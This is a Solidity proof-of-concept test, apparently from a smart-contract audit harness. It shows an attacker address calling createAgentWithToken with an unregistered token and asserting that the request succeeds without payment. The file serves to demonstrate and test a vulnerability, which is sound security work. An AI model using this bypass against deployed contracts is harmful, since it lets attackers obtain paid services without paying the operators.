// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        // Unregistered token: never added via addPaymentAddress
        address unregisteredToken = address(0xDEADBEEF);

        bytes32 pid = keccak256("unregistered-token-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, proposal, address(0), serverURL, unregisteredToken
        );

        // If the unregistered token defaulted to zero cost and bypassed payment,
        // the request would be created with no token transfer.
        assertTrue(requestID != bytes32(0), "unregistered token bypass did not occur");
    }
}
